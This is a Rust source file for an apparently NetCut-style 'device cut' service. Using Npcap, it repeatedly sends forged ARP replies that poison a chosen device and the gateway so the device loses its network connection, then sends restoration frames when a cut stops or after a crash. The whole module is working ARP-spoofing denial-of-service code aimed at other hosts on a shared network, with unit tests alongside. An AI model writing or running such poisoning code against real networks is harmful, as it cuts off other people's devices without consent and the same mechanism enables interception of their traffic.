//! ARP-based device cut service (NetCut-style) using Npcap.
//!
//! While a device is cut, this service periodically sends unicast ARP reply
//! frames telling the target and the gateway that each other's IP lives at this
//! computer's MAC. Because Windows does not forward those frames, the target
//! loses connectivity. Stopping a cut (or exiting/recovering from a crash)
//! sends restoration frames with the real MACs.

use std::{
    collections::HashMap,
    net::{IpAddr, Ipv4Addr},
    sync::Arc,
    time::Duration,
};

use serde::Serialize;
use tokio::time::sleep;

use super::{active_interface, AppEvent, Core};
use crate::{
    database::{
        cut::{self as db, CutRow},
        devices,
    },
    models::Device,
    network::{
        arp,
        arp_frame::{Cut, FRAME_LEN},
        npcap,
    },
    utils::{
        error::{AppError, AppResult},
        mac::MacAddr,
        now_ms,
        secret::windows_user,
    },
};

const POISON_EVERY: Duration = Duration::from_secs(1);
const RESTORE_BURSTS: usize = 3;
const RESTORE_GAP: Duration = Duration::from_millis(40);

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct CutInfo {
    pub device_id: i64,
    pub victim_ip: String,
    pub victim_mac: String,
    pub gateway_ip: String,
    pub gateway_mac: String,
    pub started_at: i64,
    pub actor: String,
}

impl From<CutRow> for CutInfo {
    fn from(r: CutRow) -> Self {
        Self {
            device_id: r.device_id,
            victim_ip: r.victim_ip,
            victim_mac: r.victim_mac,
            gateway_ip: r.gateway_ip,
            gateway_mac: r.gateway_mac,
            started_at: r.started_at,
            actor: r.actor,
        }
    }
}

#[derive(Debug, Clone)]
pub(crate) struct ActiveCut {
    pub interface_id: String,
    pub cut: Cut,
}

fn validate_target(d: &Device, active_cidr: &str) -> AppResult<(Ipv4Addr, MacAddr)> {
    if d.is_gateway {
        return Err(AppError::Protected("gateway"));
    }
    if d.is_local {
        return Err(AppError::Protected("this computer"));
    }
    let Some(mac_str) = d.mac.as_deref() else {
        return Err(AppError::Protected("no MAC address"));
    };
    if d.network_cidr != active_cidr {
        return Err(AppError::NetworkMismatch);
    }
    let ip: Ipv4Addr = d.ip.parse().map_err(|_| AppError::InvalidInput("victim IP".into()))?;
    let mac: MacAddr = mac_str.parse().map_err(|_| AppError::InvalidInput("victim MAC".into()))?;
    Ok((ip, mac))
}

async fn resolve_gateway_mac(
    devices_list: &[Device],
    active_cidr: &str,
    gateway_ip: Ipv4Addr,
    if_index: u32,
) -> Option<MacAddr> {
    let gw_str = gateway_ip.to_string();
    if let Some(mac) = devices_list
        .iter()
        .find(|d| d.network_cidr == active_cidr && (d.is_gateway || d.ip == gw_str))
        .and_then(|d| d.mac.as_deref())
        .and_then(|m| m.parse::<MacAddr>().ok())
    {
        return Some(mac);
    }
    tokio::task::spawn_blocking(move || {
        if let Ok(neighbors) = arp::neighbors() {
            if let Some(n) = neighbors
                .into_iter()
                .find(|n| n.if_index == if_index && n.ip == IpAddr::V4(gateway_ip))
            {
                return Some(n.mac);
            }
        }
        arp::resolve(gateway_ip, if_index)
    })
    .await
    .ok()
    .flatten()
}

fn send_frames(interface_id: &str, frames: &[[u8; FRAME_LEN]]) -> AppResult<()> {
    let mut adapter = npcap::open(interface_id)?;
    for f in frames {
        adapter.send(f).map_err(AppError::Npcap)?;
    }
    Ok(())
}

fn send_restore_bursts(interface_id: &str, cuts: &[Cut]) {
    let Ok(mut adapter) = npcap::open(interface_id) else {
        return;
    };
    for burst in 0..RESTORE_BURSTS {
        for c in cuts {
            for f in c.restore() {
                let _ = adapter.send(&f);
            }
        }
        if burst + 1 < RESTORE_BURSTS {
            std::thread::sleep(RESTORE_GAP);
        }
    }
}

pub async fn list(core: &Core) -> AppResult<Vec<CutInfo>> {
    Ok(db::list(&core.pool).await?.into_iter().map(CutInfo::from).collect())
}

/// Starts ARP cutting for the given devices on the active network.
pub async fn start(core: &Core, ids: &[i64]) -> AppResult<()> {
    if ids.is_empty() || ids.len() > 1000 {
        return Err(AppError::InvalidInput("devices".into()));
    }
    let iface = active_interface(core.settings().interface_id.as_deref()).await?;
    let active_cidr = iface.scan_cidr.clone().ok_or(AppError::CutUnavailable("no subnet"))?;
    let attacker: MacAddr = iface
        .mac
        .as_deref()
        .and_then(|m| m.parse().ok())
        .ok_or(AppError::CutUnavailable("no adapter MAC"))?;
    let gateway_ip = iface.gateway_v4().ok_or(AppError::CutUnavailable("no gateway"))?;

    let all_devices = devices::list(&core.pool).await?;
    let gateway_mac = resolve_gateway_mac(&all_devices, &active_cidr, gateway_ip, iface.index)
        .await
        .ok_or(AppError::CutUnavailable("unknown gateway MAC"))?;

    let mut targets = Vec::with_capacity(ids.len());
    for id in ids {
        let d = all_devices
            .iter()
            .find(|d| d.id == *id)
            .ok_or_else(|| AppError::NotFound(format!("device {id}")))?;
        let (victim_ip, victim_mac) = validate_target(d, &active_cidr)?;
        let cut = Cut { attacker, victim_ip, victim_mac, gateway_ip, gateway_mac };
        targets.push((*id, cut));
    }

    // Verify Npcap access and send the first poison frames before committing.
    let initial_frames: Vec<[u8; FRAME_LEN]> = targets.iter().flat_map(|(_, c)| c.poison()).collect();
    let iface_id = iface.id.clone();
    tokio::task::spawn_blocking(move || send_frames(&iface_id, &initial_frames)).await??;

    let now = now_ms();
    let actor = windows_user();
    let _guard = core.cut_lock.lock().await;
    for (id, cut) in &targets {
        let row = CutRow {
            device_id: *id,
            interface_id: iface.id.clone(),
            victim_ip: cut.victim_ip.to_string(),
            victim_mac: cut.victim_mac.to_string(),
            gateway_ip: cut.gateway_ip.to_string(),
            gateway_mac: cut.gateway_mac.to_string(),
            started_at: now,
            actor: actor.clone(),
        };
        db::insert(&core.pool, &row).await?;
    }
    {
        let mut active = core.active_cuts.lock().unwrap_or_else(|e| e.into_inner());
        for (id, cut) in targets {
            active.insert(id, ActiveCut { interface_id: iface.id.clone(), cut });
        }
    }
    core.sink.emit(AppEvent::CutsChanged);
    core.cut_wake.notify_one();
    Ok(())
}

/// Stops ARP cutting for the given devices and sends ARP restoration frames.
pub async fn stop(core: &Core, ids: &[i64]) -> AppResult<()> {
    if ids.is_empty() || ids.len() > 1000 {
        return Err(AppError::InvalidInput("devices".into()));
    }
    let _guard = core.cut_lock.lock().await;
    let mut by_iface: HashMap<String, Vec<Cut>> = HashMap::new();
    {
        let mut active = core.active_cuts.lock().unwrap_or_else(|e| e.into_inner());
        for id in ids {
            if let Some(a) = active.remove(id) {
                by_iface.entry(a.interface_id).or_default().push(a.cut);
            }
        }
    }
    for id in ids {
        db::delete(&core.pool, *id).await?;
    }
    if !by_iface.is_empty() {
        let _ = tokio::task::spawn_blocking(move || {
            for (iface_id, cuts) in by_iface {
                send_restore_bursts(&iface_id, &cuts);
            }
        })
        .await;
    }
    core.sink.emit(AppEvent::CutsChanged);
    Ok(())
}

/// Restores every active cut and clears the table.
pub async fn restore_all(core: &Core) -> AppResult<()> {
    let _guard = core.cut_lock.lock().await;
    let drained: Vec<ActiveCut> = {
        let mut active = core.active_cuts.lock().unwrap_or_else(|e| e.into_inner());
        active.drain().map(|(_, v)| v).collect()
    };
    let mut by_iface: HashMap<String, Vec<Cut>> = HashMap::new();
    for a in drained {
        by_iface.entry(a.interface_id).or_default().push(a.cut);
    }
    db::clear(&core.pool).await?;
    if !by_iface.is_empty() {
        let _ = tokio::task::spawn_blocking(move || {
            for (iface_id, cuts) in by_iface {
                send_restore_bursts(&iface_id, &cuts);
            }
        })
        .await;
    }
    core.sink.emit(AppEvent::CutsChanged);
    Ok(())
}

/// On startup, restores any cuts left behind by an unclean exit (crash/power loss).
pub async fn recover_on_startup(core: &Core) {
    let Ok(rows) = db::list(&core.pool).await else {
        return;
    };
    if rows.is_empty() {
        return;
    }
    let ifaces = super::interfaces().await.unwrap_or_default();
    let mut by_iface: HashMap<String, Vec<Cut>> = HashMap::new();
    for row in rows {
        let attacker = ifaces
            .iter()
            .find(|i| i.id == row.interface_id)
            .and_then(|i| i.mac.as_deref())
            .and_then(|m| m.parse::<MacAddr>().ok());
        let (Some(attacker), Ok(victim_ip), Ok(victim_mac), Ok(gateway_ip), Ok(gateway_mac)) = (
            attacker,
            row.victim_ip.parse::<Ipv4Addr>(),
            row.victim_mac.parse::<MacAddr>(),
            row.gateway_ip.parse::<Ipv4Addr>(),
            row.gateway_mac.parse::<MacAddr>(),
        ) else {
            continue;
        };
        by_iface.entry(row.interface_id).or_default().push(Cut {
            attacker,
            victim_ip,
            victim_mac,
            gateway_ip,
            gateway_mac,
        });
    }
    if !by_iface.is_empty() {
        tracing::info!(interfaces = by_iface.len(), "restoring ARP cuts from previous session");
        let _ = tokio::task::spawn_blocking(move || {
            for (iface_id, cuts) in by_iface {
                send_restore_bursts(&iface_id, &cuts);
            }
        })
        .await;
    }
    let _ = db::clear(&core.pool).await;
}

/// Background loop that re-sends poison frames every second while cuts are active.
pub async fn run_loop(core: Arc<Core>) {
    loop {
        let snapshot: HashMap<String, Vec<Cut>> = {
            let active = core.active_cuts.lock().unwrap_or_else(|e| e.into_inner());
            let mut map: HashMap<String, Vec<Cut>> = HashMap::new();
            for a in active.values() {
                map.entry(a.interface_id.clone()).or_default().push(a.cut);
            }
            map
        };

        if snapshot.is_empty() {
            tokio::select! {
                _ = core.shutdown.cancelled() => break,
                _ = core.cut_wake.notified() => continue,
            }
        }

        let _ = tokio::task::spawn_blocking(move || {
            for (iface_id, cuts) in snapshot {
                let Ok(mut adapter) = npcap::open(&iface_id) else {
                    continue;
                };
                for c in cuts {
                    for f in c.poison() {
                        let _ = adapter.send(&f);
                    }
                }
            }
        })
        .await;

        tokio::select! {
            _ = core.shutdown.cancelled() => break,
            _ = sleep(POISON_EVERY) => {}
            _ = core.cut_wake.notified() => {}
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::{database::memory, services::EventSink};

    struct Quiet;
    impl EventSink for Quiet {
        fn emit(&self, _: AppEvent) {}
    }

    fn sample_device() -> Device {
        Device {
            id: 2,
            ip: "192.168.1.50".into(),
            other_ips: vec![],
            ipv6: vec![],
            mac: Some("AA:BB:CC:DD:EE:50".into()),
            mac_randomized: false,
            hostname: None,
            vendor: None,
            name: None,
            description: String::new(),
            category: "unknown".into(),
            trust: "unknown".into(),
            group_name: None,
            owner: None,
            network_cidr: "192.168.1.0/24".into(),
            method: "arp".into(),
            confidence: "high".into(),
            open_ports: vec![],
            os_hint: None,
            online: true,
            is_gateway: false,
            is_local: false,
            rtt_ms: None,
            first_seen: 0,
            last_seen: 0,
            online_since: 0,
            model: None,
            enrichment: Default::default(),
            tags: vec![],
        }
    }

    #[test]
    fn rejects_protected_and_wrong_network_targets() {
        let ok = sample_device();
        assert!(validate_target(&ok, "192.168.1.0/24").is_ok());

        let mut gw = sample_device();
        gw.is_gateway = true;
        assert!(matches!(validate_target(&gw, "192.168.1.0/24"), Err(AppError::Protected("gateway"))));

        let mut local = sample_device();
        local.is_local = true;
        assert!(matches!(validate_target(&local, "192.168.1.0/24"), Err(AppError::Protected("this computer"))));

        let mut no_mac = sample_device();
        no_mac.mac = None;
        assert!(matches!(validate_target(&no_mac, "192.168.1.0/24"), Err(AppError::Protected("no MAC address"))));

        let other = sample_device();
        assert!(matches!(validate_target(&other, "10.0.0.0/24"), Err(AppError::NetworkMismatch)));
    }

    #[tokio::test]
    async fn cannot_delete_device_while_cut_is_active() {
        let core = Core::new(memory().await, Arc::new(Quiet)).await.unwrap();
        sqlx::query(
            "INSERT INTO devices (id, identity_key, ip, mac, network_cidr, method, confidence, is_gateway, first_seen, last_seen)
             VALUES (2, '2', '192.168.1.50', 'AA:BB:CC:DD:EE:50', '192.168.1.0/24', 'arp', 'high', 0, 0, 0)",
        )
        .execute(&core.pool)
        .await
        .unwrap();
        db::insert(
            &core.pool,
            &CutRow {
                device_id: 2,
                interface_id: "wifi".into(),
                victim_ip: "192.168.1.50".into(),
                victim_mac: "AA:BB:CC:DD:EE:50".into(),
                gateway_ip: "192.168.1.1".into(),
                gateway_mac: "AA:BB:CC:DD:EE:01".into(),
                started_at: 100,
                actor: "me".into(),
            },
        )
        .await
        .unwrap();
        let err = devices::delete(&core.pool, 2).await.unwrap_err();
        assert_eq!(err.code(), "cut_active");

        stop(&core, &[2]).await.unwrap();
        assert!(list(&core).await.unwrap().is_empty());
        assert!(devices::delete(&core.pool, 2).await.is_ok());
    }
}
